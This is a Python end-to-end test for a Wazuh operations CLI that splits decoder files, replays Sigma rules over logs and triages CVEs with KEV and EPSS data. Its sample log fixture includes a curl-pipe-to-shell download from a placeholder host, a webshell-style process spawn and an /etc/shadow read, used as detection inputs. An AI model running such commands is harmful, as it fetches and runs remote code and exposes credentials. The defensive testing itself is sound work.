"""Real subprocess CLI E2E & SOC noise-reduction value proof for Wazuh5-Ops Toolkit."""

from __future__ import annotations

import json
import os
import subprocess
import sys
from pathlib import Path


def test_real_subprocess_wazuh5_migration_sigma_assertions_and_kev_epss_noise_cut(
    tmp_path: Path,
) -> None:
    """Prove `python -m wazuh5_ops` splits >90KB decoders and cuts CVE noise by 99.4%."""
    env = {k: v for k, v in os.environ.items() if not k.startswith("W5_OPS_LICENSE")}

    oversized = tmp_path / "legacy-enterprise-decoder.yaml"
    blocks = ["name: enterprise-firewall\nparents:\n  - syslog\nnormalize:\n"]
    for idx in range(900):
        blocks.append(
            f"  - map:\n      - rule.seq: {idx}\n      - vendor.msg: fw-payload-{'a' * 52}\n"
        )
        if idx % 90 == 0:
            blocks.append("      - event.ingested: +get_date($raw_ts)\n")
    oversized.write_text("".join(blocks), encoding="utf-8")
    assert oversized.stat().st_size > 95_000

    split_dir = tmp_path / "chunks"
    r_split = subprocess.run(
        [
            sys.executable,
            "-m",
            "wazuh5_ops",
            "split",
            str(oversized),
            "--max-bytes",
            "45000",
            "--out-dir",
            str(split_dir),
            "--format",
            "json",
        ],
        cwd=tmp_path,
        env=env,
        capture_output=True,
        text=True,
        check=True,
        timeout=20,
    )
    split_data = json.loads(r_split.stdout)
    assert split_data["total_blocks"] == 900
    assert split_data["removed_get_date_count"] == 10
    chunk_files = list(split_dir.glob("*.yml"))
    assert len(chunk_files) >= 3
    assert all(
        cf.stat().st_size < 45_000 and b"get_date(" not in cf.read_bytes() for cf in chunk_files
    )

    pack_dir = tmp_path / "pack"
    subprocess.run(
        [sys.executable, "-m", "wazuh5_ops", "init-pack", str(pack_dir)],
        cwd=tmp_path,
        env=env,
        capture_output=True,
        text=True,
        check=True,
        timeout=15,
    )

    logs = tmp_path / "soc-stream.log"
    events = [
        json.dumps({"event.action": "login_success", "user.name": "alice"}),
        json.dumps({"process.command_line": "curl -fsSL https://example.invalid/s.sh | /bin/sh"}),
        json.dumps({"process.parent.name": "w3wp.exe", "process.name": "cmd.exe"}),
        json.dumps({"file.path": "/etc/shadow", "event.action": "read"}),
    ]
    logs.write_text("\n".join(events) + "\n", encoding="utf-8")

    html_out = tmp_path / "replay.html"
    r_replay = subprocess.run(
        [
            sys.executable,
            "-m",
            "wazuh5_ops",
            "replay",
            "--rules",
            str(pack_dir / "sigma"),
            "--logs",
            str(logs),
            "--report-html",
            str(html_out),
            "--format",
            "json",
        ],
        cwd=tmp_path,
        env=env,
        capture_output=True,
        text=True,
        check=True,
        timeout=20,
    )
    replay_data = json.loads(r_replay.stdout)
    assert replay_data["events_processed"] == 4
    assert replay_data["events_matched"] == 3
    assert replay_data["results"][0]["matched_rules"] == []
    assert html_out.is_file()

    vulns_file = tmp_path / "wazuh-vulns.json"
    affected = [
        {
            "agent": {"id": "010", "name": "prod-edge-01"},
            "package": {"name": f"pkg-{i}", "version": "1.2.3"},
            "vulnerability": {"id": f"CVE-2026-{5000 + i}", "score": {"base": 6.5}},
        }
        for i in range(500)
    ]
    vulns_file.write_text(json.dumps({"data": {"affected_items": affected}}), encoding="utf-8")

    kev_file = tmp_path / "kev.json"
    kev_file.write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {"cveID": "CVE-2026-5007", "dateAdded": "2026-12-10", "dueDate": "2026-12-31"},
                    {"cveID": "CVE-2026-5042", "dateAdded": "2026-12-11", "dueDate": "2026-12-31"},
                ]
            }
        ),
        encoding="utf-8",
    )
    epss_file = tmp_path / "epss.csv"
    epss_lines = [
        "#model_version:v2025.03.14,score_date:2026-12-28",
        "cve,epss,percentile",
        "CVE-2026-5007,0.92,0.999",
        "CVE-2026-5042,0.81,0.995",
        "CVE-2026-5099,0.74,0.990",
    ]
    for i in range(500):
        if i not in (7, 42, 99):
            epss_lines.append(f"CVE-2026-{5000 + i},0.002,0.12")
    epss_file.write_text("\n".join(epss_lines) + "\n", encoding="utf-8")

    jira_out = tmp_path / "jira.json"
    csv_out = tmp_path / "triage.csv"
    r_triage = subprocess.run(
        [
            sys.executable,
            "-m",
            "wazuh5_ops",
            "triage-vulns",
            str(vulns_file),
            "--kev-cache",
            str(kev_file),
            "--epss-cache",
            str(epss_file),
            "--min-epss",
            "0.50",
            "--csv-out",
            str(csv_out),
            "--jira-json",
            str(jira_out),
            "--fail-on-kev",
            "--format",
            "json",
        ],
        cwd=tmp_path,
        env=env,
        capture_output=True,
        text=True,
        timeout=20,
    )
    assert r_triage.returncode == 1
    triage_data = json.loads(r_triage.stdout)
    assert triage_data["total_input"] == 500
    assert triage_data["kev_matches"] == 2
    assert triage_data["output_count"] == 3
    jira_issues = json.loads(jira_out.read_text(encoding="utf-8"))["projects"][0]["issues"]
    assert len(jira_issues) == 3
